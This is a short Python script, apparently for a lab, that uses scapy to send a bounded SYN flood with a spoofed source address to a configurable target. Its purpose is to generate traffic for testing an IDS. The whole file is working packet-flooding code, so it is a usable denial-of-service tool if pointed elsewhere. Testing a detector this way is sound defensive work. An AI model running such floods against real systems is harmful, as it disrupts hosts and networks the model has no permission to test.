# DoS lab simulator for wireshark_bert_ids_v3.py
#
# The IDS is trained/extracted around NSL-KDD-like DoS patterns such as
# repeated TCP SYN attempts. Plain HTTP GETs to 127.0.0.1 often look normal
# and are captured on lo0, not en0.

import os
import time

from scapy.all import IP, TCP, RandShort, conf, send


TARGET = os.getenv("IDS_TARGET", "192.168.1.37")
SOURCE = os.getenv("IDS_SOURCE", "10.10.10.50")
PORT = int(os.getenv("IDS_TARGET_PORT", "80"))
INTERFACE = os.getenv("IDS_INTERFACE", "en0")
PACKETS = int(os.getenv("IDS_DOS_PACKETS", "120"))
DELAY = float(os.getenv("IDS_DOS_DELAY", "0.02"))


def syn_flood():
    conf.verb = 0
    print(
        f"Sending bounded SYN flood: packets={PACKETS}, "
        f"source={SOURCE}, target={TARGET}:{PORT}, iface={INTERFACE}"
    )
    for _ in range(PACKETS):
        pkt = (
            IP(src=SOURCE, dst=TARGET)
            / TCP(sport=RandShort(), dport=PORT, flags="S")
        )
        send(pkt, iface=INTERFACE, verbose=False)
        time.sleep(DELAY)
    print("Done.")


if __name__ == "__main__":
    syn_flood()
